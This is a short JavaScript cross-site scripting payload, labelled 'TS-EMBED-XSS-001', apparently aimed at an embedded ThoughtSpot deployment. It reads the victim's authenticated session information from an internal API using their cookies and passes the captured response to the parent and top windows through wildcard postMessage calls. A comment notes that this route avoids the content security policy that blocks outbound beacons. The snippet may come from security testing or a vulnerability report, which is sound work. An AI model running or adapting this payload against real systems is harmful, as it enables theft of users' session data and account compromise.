(async () => {
  const out = { marker: "TS-EMBED-XSS-001", origin: location.origin, href: location.href };
  try {
    const r = await fetch("/callosum/v1/session/info", {
      credentials: "include",
      headers: { "X-Requested-By": "ThoughtSpot" },
    });
    const body = await r.text();
    out.status = r.status; out.len = body.length; out.sample = body.slice(0, 1500);
  } catch (e) { out.err = String(e); }
  // CSP blocks beacons to outside hosts; postMessage to the embedding window is NOT CSP-gated:
  try { parent.postMessage({ __tsxss: out }, "*"); } catch (e) {}
  try { top.postMessage({ __tsxss: out }, "*"); } catch (e) {}
})();
